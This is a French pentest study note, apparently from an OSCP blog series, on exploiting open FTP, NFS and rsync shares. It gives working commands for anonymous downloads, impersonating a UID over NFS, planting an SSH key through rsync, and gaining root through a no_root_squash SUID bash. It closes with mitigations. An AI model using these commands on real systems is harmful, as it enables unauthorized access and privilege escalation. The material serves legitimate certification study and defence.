---
lang: fr
title: "FTP, NFS et rsync : lire, puis écrire"
permalink: /posts/ftp-nfs-and-rsync-open-shares/
date: 2026-12-27 12:00:00 +0100
categories: [OSCP Notes, Services]
tags: [oscp, ftp, nfs, rsync, linux]
description: "Trois façons de partager des fichiers, les deux mêmes questions, et pourquoi root chez vous peut devenir root sur le serveur."
---

## Quand l'utiliser

Quand le port 21, 873, 111 ou 2049 est ouvert. Ces trois services fonctionnent souvent sans mot de passe, car ils ont été installés pour un réseau de confiance.

## Commandes rapides

FTP : vérifiez l'accès anonyme et copiez tout d'un coup.

```bash
nmap -p21 --script ftp-anon,ftp-syst 10.10.10.10
wget -m --no-passive ftp://anonymous:anonymous@10.10.10.10/
```

NFS : listez les exports, montez-en un, regardez les identifiants numériques.

```bash
showmount -e 10.10.10.10
sudo mount -t nfs -o vers=3,nolock 10.10.10.10:/srv/share /mnt/nfs
ls -lan /mnt/nfs
```

rsync : listez les modules, puis le contenu.

```bash
rsync rsync://10.10.10.10/
rsync --list-only rsync://10.10.10.10/backup/
rsync -av rsync://10.10.10.10/backup/ ./backup/
```

## Comment ça marche

Posez toujours les deux mêmes questions : **que puis-je lire, et où arrive ce que j'écris ?**

| Endroit accessible en écriture | Ce qu'il permet |
|---|---|
| une racine web | une page qui exécute du code, voir [l'envoi de fichiers](/posts/file-upload-find-the-check-that-fails/) |
| un répertoire personnel | une clé SSH dans `.ssh/authorized_keys` |
| un dossier de scripts lancés par une tâche | du code exécuté par le propriétaire de la tâche |
| un dossier ordinaire | rien à lui seul |

Avec un répertoire personnel accessible en écriture dans rsync :

```bash
rsync -av ./authorized_keys rsync://10.10.10.10/home_user/.ssh/
```

### NFS croit le numéro, pas la personne

Dans son mode habituel, NFS reçoit un numéro d'utilisateur du client et le croit. Si un fichier appartient au numéro 1005, créez un utilisateur avec ce numéro sur votre machine :

```bash
sudo useradd -u 1005 nfsuser
sudo -u nfsuser ls -la /mnt/nfs/home
```

Seul root est traité à part : par défaut, le serveur le transforme en utilisateur sans privilège (`root_squash`). Quand un export porte **`no_root_squash`**, cette protection disparaît. Il vous faut un shell sur le serveur pour en profiter. Là, copiez son propre shell dans le partage :

```bash
cp /bin/bash /srv/share/bash
```

Sur votre machine, en root, changez le propriétaire et posez le bit SUID :

```bash
sudo chown root:root /mnt/nfs/bash
sudo chmod 4755 /mnt/nfs/bash
```

Puis, sur le serveur :

```bash
/srv/share/bash -p
```

Copier le binaire du serveur, et non le vôtre, évite les erreurs de bibliothèques. Dans `/etc/exports`, l'option est visible par tous.

## Erreurs fréquentes

- **Transférer en mode texte en FTP.** Les binaires arrivent abîmés. Tapez `binary` avant `get`.
- **Oublier `-p` avec bash.** Sans lui, le shell abandonne les privilèges.
- **Un montage avec `nosuid`.** Si le partage est lui-même monté avec cette option sur la machine où vous êtes, le bit SUID est ignoré.
- **NFSv4 avec des noms.** Si tous les fichiers appartiennent à `nobody`, montez en version 3.
- **Un module rsync absent de la liste.** Il peut être masqué, et répondre quand même à son nom.
- **Laisser le shell SUID derrière soi.** Supprimez-le dès que vous avez votre preuve.

## Détection et atténuation

- Désactiver le FTP anonyme, ou le limiter à la lecture dans un dossier à part. Préférer SFTP.
- En NFS, garder `root_squash`, nommer les machines autorisées au lieu de `*`, monter avec `nosuid`, et utiliser Kerberos (`sec=krb5p`) pour les données sensibles.
- En rsync, définir `auth users`, `read only = yes` et `hosts allow` pour chaque module.
- Surveiller les changements de `authorized_keys`, et les nouveaux fichiers SUID hors des dossiers système.

## Références

- [exports(5) : options NFS](https://man7.org/linux/man-pages/man5/exports.5.html)
- [rsyncd.conf](https://download.samba.org/pub/rsync/rsyncd.conf.5)
- [MITRE ATT&CK T1039 : Data from Network Shared Drive](https://attack.mitre.org/techniques/T1039/)
